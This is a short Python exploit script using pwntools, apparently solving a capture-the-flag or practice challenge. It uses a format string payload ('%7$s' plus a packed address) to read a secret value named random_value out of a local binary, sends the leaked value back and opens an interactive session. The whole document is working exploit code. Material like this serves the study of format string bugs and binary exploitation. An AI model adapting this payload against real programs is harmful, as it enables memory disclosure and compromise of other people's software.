from pwn import *
import re

elf = ELF('fs-arbt-read-64')
io = elf.process()

# random variable
random = elf.symbols['random_value']

# arbitrary read

payload = b"%7$sAAAA"
payload += p64(random)

# leak a value
io.sendlineafter(b"first:", payload)
temp = io.recvuntil(b"AAAA")
leak = u32(temp[:4])
print(hex(leak))
io.sendlineafter(b"random?", hex(leak).encode())
io.interactive()
